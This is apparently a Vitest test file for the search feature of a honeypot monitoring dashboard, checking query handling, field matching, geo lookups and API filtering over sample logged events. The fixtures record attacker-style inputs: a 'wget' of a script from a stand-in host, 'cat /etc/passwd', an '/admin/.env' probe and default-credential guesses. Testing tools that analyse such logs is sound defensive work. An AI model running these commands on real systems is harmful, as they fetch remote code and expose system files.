import fs from "node:fs/promises"
import path from "node:path"
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from "vitest"
import { NextRequest } from "next/server"
import type { GeoInfo, GideonEvent, Stats } from "@/lib/types"
import { eventMatcher, parseFilter } from "@/lib/filters"
import { filterHistory, geoIpsMatching, MAX_QUERY, normalizeQuery, searchMatcher } from "@/lib/search"
import { withSearch } from "@/components/search"

// Global search: one literal, case-insensitive query over every view. Documentation IPs,
// made-up hosts and services only.

const A = "203.0.113.10" // LLM SSH session + HTTP probe with host, TLS name and UA
const B = "198.51.100.20" // plain SSH brute force
const C = "192.0.2.30" // no geo entry

const MIN = 60_000
const at = (minutesAgo: number) => new Date(Date.now() - minutesAgo * MIN).toISOString().replace(/\.\d+Z$/, "Z")

function ev(e: Partial<GideonEvent>): GideonEvent {
  return {
    DateTime: at(30), RemoteAddr: `${e.SourceIp}:40000`, Protocol: "SSH", Command: "", CommandOutput: "", Status: "Stateless",
    Msg: "", ID: "", Environ: "", User: "", Password: "", Client: "", Headers: "", Cookies: "", UserAgent: "", HostHTTPRequest: "",
    Body: "", HTTPMethod: "", RequestURI: "", Description: "", SourceIp: "", SourcePort: "40000", TLSServerName: "", Handler: "",
    ...e,
  }
}

const EVENTS: GideonEvent[] = [
  ev({ DateTime: at(50), SourceIp: A, Description: "SSH decoy LLM", Msg: "New SSH Login Attempt", User: "root", Password: "Hunter2-example" }),
  ev({ DateTime: at(48), SourceIp: A, Description: "SSH decoy LLM", Status: "Interaction", ID: "sess-1", User: "root", Command: "wget http://files.example.net/x.sh", Handler: "LLMHoneypot" }),
  ev({
    DateTime: at(40), SourceIp: A, Protocol: "HTTP", Description: "Web decoy", HTTPMethod: "GET", RequestURI: "/admin/.env?a=(1)",
    UserAgent: "ExampleScanner/1.0 (+probe)", HostHTTPRequest: "shop.example.org", TLSServerName: "tls-only.example.com",
    HeadersMap: { "X-Trace": ["trace-in-header"] },
  }),
  ev({ DateTime: at(20), SourceIp: B, Description: "SSH decoy", User: "admin", Password: "admin" }),
  ev({ DateTime: at(19), SourceIp: B, Description: "SSH decoy", User: "oracle", Password: "123456", Client: "SSH-2.0-ExampleClient" }),
  ev({ DateTime: at(10), SourceIp: C, Description: "SSH decoy", Status: "Interaction", ID: "sess-2", Command: "cat /etc/passwd" }),
]

const GEO: Record<string, GeoInfo> = {
  [A]: { country: "XA", countryName: "Eastmarch", city: "Example City", lat: 10, lon: 20, asn: "AS64500", org: "Example Net" },
  [B]: { country: "XB", countryName: "Northvale", city: "", lat: -5, lon: 30, asn: "AS64501", org: "Sample Hosting" },
}

const SERVICES: Record<string, string> = {
  "ssh-llm.yaml": `protocol: ssh\naddress: ":2222"\ndescription: SSH decoy LLM\ncommands:\n  - regex: ^(.+)$\n    plugin: LLMHoneypot\n`,
  "ssh.yaml": `protocol: ssh\naddress: ":22"\ndescription: SSH decoy\ncommands:\n  - regex: ^(.+)$\n    handler: "command not found"\n`,
  "http.yaml": `protocol: http\naddress: ":80"\ndescription: Web decoy\ncommands:\n  - regex: .*\n    handler: ok\n`,
}

describe("query normalisation", () => {
  it("trims, drops control characters and caps the length", () => {
    expect(normalizeQuery(null)).toBe("")
    expect(normalizeQuery("   ")).toBe("")
    expect(normalizeQuery("  root \n\t admin\u0000x ")).toBe("root   admin x")
    const long = normalizeQuery("a".repeat(MAX_QUERY + 50))
    expect(long).toHaveLength(MAX_QUERY)
  })

  it("survives a round trip through the URL, whatever it contains", () => {
    for (const q of ["203.0.113.10", "a&b=c", "#frag + plus", "100% /x?y=1", ".*( [", `"quoted" <tag>`, "ümlaut ✓"]) {
      const url = new URL(withSearch("/api/events?range=24h", q), "http://localhost")
      expect(url.searchParams.get("range")).toBe("24h")
      expect(parseFilter(url.searchParams).q).toBe(q)
    }
    expect(withSearch("/api/stats", "")).toBe("/api/stats")
    expect(withSearch("/api/stats", "x y")).toBe("/api/stats?q=x+y")
  })

  it("an empty or blank q means no search", () => {
    expect(parseFilter(new URLSearchParams("q=")).q).toBeUndefined()
    expect(parseFilter(new URLSearchParams("q=%20%20")).q).toBeUndefined()
    const all = EVENTS.filter(eventMatcher(parseFilter(new URLSearchParams(""))))
    expect(EVENTS.filter(eventMatcher(parseFilter(new URLSearchParams("q="))))).toEqual(all)
    expect(EVENTS.filter(searchMatcher(""))).toEqual(EVENTS)
  })
})

describe("search matcher (log file source)", () => {
  const geo = new Map(Object.entries(GEO))
  const hits = (q: string) => {
    const needle = normalizeQuery(q).toLowerCase()
    return EVENTS.filter(searchMatcher(q, geoIpsMatching(needle, geo))).length
  }

  it.each([
    ["source IP", A, 3],
    ["partial IP", "198.51.100", 2],
    ["Host header", "SHOP.example.org", 1],
    ["TLS server name", "tls-only.example", 1],
    ["user agent", "examplescanner/1.0", 1],
    ["username", "oracle", 1],
    ["password", "hunter2", 1],
    ["command", "/etc/passwd", 1],
    ["URL in a command", "files.example.net", 1],
    ["request path", "/admin/.env", 1],
    ["service name", "web decoy", 1],
    ["protocol", "http", 2], // the HTTP event, plus the wget URL
    ["client banner", "exampleclient", 1],
    ["header value", "trace-in-header", 1],
    ["country code", "xb", 2],
    ["country name", "eastmarch", 3],
    ["ASN", "AS64501", 2],
    ["organisation", "sample hosting", 2],
  ])("matches by %s", (_, q, n) => {
    expect(hits(q as string)).toBe(n)
  })

  it("matches the derived kind (e.g. SSH-LLM) case-insensitively", () => {
    const withKind = EVENTS.map((e) => (e.Description === "SSH decoy LLM" ? { ...e, Kind: "SSH-LLM" } : e))
    expect(withKind.filter(searchMatcher("ssh-llm")).length).toBe(2)
  })

  it("treats regex and glob characters literally", () => {
    expect(hits(".*")).toBe(0)
    expect(hits(".*( [")).toBe(0)
    expect(hits("[")).toBe(0)
    expect(hits("a=(1)")).toBe(1) // matches the literal text in the request path
    expect(hits("(+probe)")).toBe(1)
    expect(hits("^root$")).toBe(0)
  })

  it("never matches across two fields", () => {
    // User "root" is followed by Password "Hunter2-example" on the first event.
    expect(hits("roothunter2")).toBe(0)
    expect(hits("root hunter2")).toBe(0)
  })

  it("combines with the other filters", () => {
    const f = parseFilter(new URLSearchParams(`q=${encodeURIComponent(A)}&protocol=HTTP`))
    expect(EVENTS.filter(eventMatcher(f)).length).toBe(1)
  })
})

describe("geo matches are memoised per (needle, geo map)", () => {
  it("reuses the result for the same needle and map, and starts afresh for a reloaded map", () => {
    const geo = new Map(Object.entries(GEO))
    const first = geoIpsMatching("northvale", geo)
    expect([...first]).toEqual([B])
    expect(geoIpsMatching("northvale", geo)).toBe(first) // no second scan
    expect(geoIpsMatching("eastmarch", geo)).not.toBe(first)
    // A reloaded geo file is a new map: its own (possibly different) answer.
    const reloaded = new Map([[C, { ...GEO[B] }]])
    expect([...geoIpsMatching("northvale", reloaded)]).toEqual([C])
    expect([...geoIpsMatching("northvale", geo)]).toEqual([B])
  })

  it("keeps a bounded number of needles per map, least recently used first out", () => {
    const geo = new Map(Object.entries(GEO))
    const kept = geoIpsMatching("example", geo)
    const dropped = geoIpsMatching("xb", geo)
    for (let i = 0; i < 60; i++) {
      geoIpsMatching(`needle-${i}`, geo)
      geoIpsMatching("example", geo) // stays recently used
    }
    expect(geoIpsMatching("example", geo)).toBe(kept)
    const again = geoIpsMatching("xb", geo)
    expect(again).not.toBe(dropped) // evicted, so scanned again
    expect([...again]).toEqual([...dropped])
  })

  it("returns nothing (and caches nothing) without a needle or a map", () => {
    expect(geoIpsMatching("", new Map(Object.entries(GEO))).size).toBe(0)
    expect(geoIpsMatching("xa", null).size).toBe(0)
  })
})

describe("alert history under a search", () => {
  const H = [
    { id: "1", ruleName: "Brute force", groups: [{ key: A, count: 3 }, { key: B, count: 9 }] },
    { id: "2", ruleName: "Secret file probe", groups: [{ key: C, count: 1 }] },
    { id: "3", ruleName: "Attacker logged in", groups: [{ key: "oracle", count: 1 }] },
  ]
  it("keeps entries by rule name, else only their matching groups", () => {
    expect(filterHistory(H, "")).toBe(H)
    expect(filterHistory(H, "secret").map((e) => e.id)).toEqual(["2"])
    const byIp = filterHistory(H, B)
    expect(byIp).toEqual([{ id: "1", ruleName: "Brute force", groups: [{ key: B, count: 9 }] }])
    expect(filterHistory(H, ".*")).toEqual([])
  })
})

describe("Loki line filter", () => {
  it("is empty without a query", async () => {
    const { searchLineFilter } = await import("@/lib/server/loki")
    expect(searchLineFilter("")).toBe("")
    expect(searchLineFilter("  ")).toBe("")
  })

  it("escapes regex characters and quotes, case-insensitively", async () => {
    const { searchLineFilter } = await import("@/lib/server/loki")
    const f = searchLineFilter('.*( ["x"')
    expect(f.startsWith(' |~ "')).toBe(true)
    const regex = JSON.parse(f.slice(4)) as string // the LogQL string uses JSON escapes
    expect(regex.startsWith("(?i)(?:")).toBe(true)
    // In the log line the quotes are JSON-escaped; every regex metacharacter is escaped.
    expect(regex).toContain(String.raw`\.\*\( \[\\"x\\"`)
    const body = regex.slice("(?i)(?:".length, -1)
    expect(new RegExp(body, "i").test(String.raw`"Command":".*( [\"x\""`)).toBe(true)
    expect(new RegExp(body, "i").test(`"Command":"anything"`)).toBe(false)
  })

  it("matches < > & as Go writes them in JSON, and geo-matched IPs", async () => {
    const { searchLineFilter } = await import("@/lib/server/loki")
    const regex = JSON.parse(searchLineFilter("<a&b>", new Set([A])).slice(4)) as string
    const body = regex.slice("(?i)(?:".length, -1)
    expect(new RegExp(body).test(String.raw`"Msg":"\u003ca\u0026b\u003e"`)).toBe(true)
    expect(new RegExp(body).test(`"SourceIp":"${A}"`)).toBe(true)
    expect(new RegExp(body).test(`"SourceIp":"${A.replace(/\./g, "x")}"`)).toBe(false)
  })
})

// ---- APIs over a small log file ----

let dir: string
beforeAll(async () => {
  const base = path.join(process.cwd(), ".tmp")
  await fs.mkdir(base, { recursive: true })
  dir = await fs.mkdtemp(path.join(base, "search-"))
})
afterAll(() => fs.rm(dir, { recursive: true, force: true }))
afterEach(() => vi.unstubAllEnvs())

async function setup() {
  const d = await fs.mkdtemp(path.join(dir, "case-"))
  const log = path.join(d, "gideon.log")
  const lines = [...EVENTS].reverse().map((e) => JSON.stringify({ level: "info", msg: "New Event", event: e }))
  await fs.writeFile(log, lines.join("\n") + "\n")
  const svcDir = path.join(d, "services")
  await fs.mkdir(svcDir)
  for (const [f, y] of Object.entries(SERVICES)) await fs.writeFile(path.join(svcDir, f), y)
  const geo = path.join(d, "geo.json")
  await fs.writeFile(geo, JSON.stringify(GEO))
  const env = {
    GIDEON_LOG_FILE: log,
    GIDEON_SERVICES_DIR: svcDir,
    GIDEON_DEMO: "false",
    GIDEON_ENV_FILE: path.join(d, ".env"),
    DASHBOARD_DATA_DIR: d,
    DASHBOARD_GEO_FILE: geo,
  }
  vi.resetModules()
  for (const [k, v] of Object.entries(env)) vi.stubEnv(k, v)
  const g = globalThis as { __statsCache?: Map<string, unknown>; __statsSearchCache?: Map<string, unknown> }
  g.__statsCache?.clear()
  g.__statsSearchCache?.clear()
  return {
    events: await import("@/app/api/events/route"),
    stats: await import("@/app/api/stats/route"),
    ip: await import("@/app/api/insights/ip/route"),
  }
}

const get = (p: string) => new NextRequest(`http://localhost${p}`)
const q = (s: string) => encodeURIComponent(s)
type Page = { total: number; items: GideonEvent[] }

describe("search through the APIs", () => {
  it("filters the events list, including by derived kind and geo", async () => {
    const { events } = await setup()
    const total = async (query: string) => ((await (await events.GET(get(`/api/events?range=all${query}`))).json()) as Page).total
    expect(await total("")).toBe(EVENTS.length)
    expect(await total("&q=")).toBe(EVENTS.length)
    expect(await total(`&q=${q("ssh-llm")}`)).toBe(2)
    expect(await total(`&q=${q("Northvale")}`)).toBe(2)
    expect(await total(`&q=${q("shop.example.org")}`)).toBe(1)
    expect(await total(`&q=${q(".*( [")}`)).toBe(0)
  })

  it("filters the overview stats, and q empty gives the unfiltered numbers", async () => {
    const { stats } = await setup()
    const totals = async (query: string) => ((await (await stats.GET(get(`/api/stats?range=24h${query}`))).json()) as Stats).totals
    const all = await totals("")
    expect(all.events).toBe(EVENTS.length)
    expect(await totals("&q=")).toEqual(all)
    const b = await totals(`&q=${q(B)}`)
    expect(b.events).toBe(2)
    expect(b.uniqueIps).toBe(1)
    expect((await totals(`&q=${q("[")}`)).events).toBe(0)
  })

  it("reports whether geo data is loaded (for the map's attribution)", async () => {
    const loaded = async () => ((await (await (await setup()).stats.GET(get("/api/stats?range=24h"))).json()) as Stats).geoLoaded
    expect(await loaded()).toBe(true)
    const empty = path.join(dir, "empty-geo.json")
    await fs.writeFile(empty, "{}")
    for (const geoFile of [empty, path.join(dir, "missing.json"), ""]) {
      await setup()
      vi.stubEnv("DASHBOARD_GEO_FILE", geoFile)
      vi.resetModules()
      const fresh = await import("@/app/api/stats/route")
      ;(globalThis as { __statsCache?: Map<string, unknown> }).__statsCache?.clear()
      expect(((await (await fresh.GET(get("/api/stats?range=24h"))).json()) as Stats).geoLoaded).toBe(false)
    }
  })

  it("filters an IP profile to the matching events", async () => {
    const { ip } = await setup()
    const profile = async (query: string) => (await (await ip.GET(get(`/api/insights/ip?ip=${A}${query}`))).json()) as { total: number }
    expect((await profile("")).total).toBe(3)
    expect((await profile(`&q=${q("wget")}`)).total).toBe(1)
  })

  it("keeps at most SEARCH_CACHE_MAX searched stats, least recently used first out", async () => {
    await setup()
    const { getStats, SEARCH_CACHE_MAX } = await import("@/lib/server/stats-cache")
    const g = globalThis as { __statsCompute?: (range: string, q: string) => Promise<unknown>; __statsSearchCache?: Map<string, unknown> }
    const prev = g.__statsCompute
    const seen: string[] = []
    g.__statsCompute = async (range, query) => (seen.push(`${range}:${query}`), { range, q: query })
    try {
      await getStats("24h", "keep")
      for (let i = 0; i < SEARCH_CACHE_MAX + 15; i++) {
        await getStats("24h", `q${i}`)
        await getStats("24h", "keep") // stays recently used, so never evicted
      }
      expect(g.__statsSearchCache?.size).toBe(SEARCH_CACHE_MAX)
      expect(seen.filter((s) => s === "24h:keep")).toHaveLength(1)
      await getStats("24h", "q0") // evicted long ago: computed again
      expect(seen.filter((s) => s === "24h:q0")).toHaveLength(2)
      // The same query on another range is its own entry; an empty query never uses this cache.
      await getStats("7d", "keep")
      expect(seen).toContain("7d:keep")
      await getStats("24h", "")
      expect([...(g.__statsSearchCache?.keys() ?? [])].some((k) => k.endsWith("\u0000"))).toBe(false)
    } finally {
      g.__statsCompute = prev
      g.__statsSearchCache?.clear()
    }
  })
})
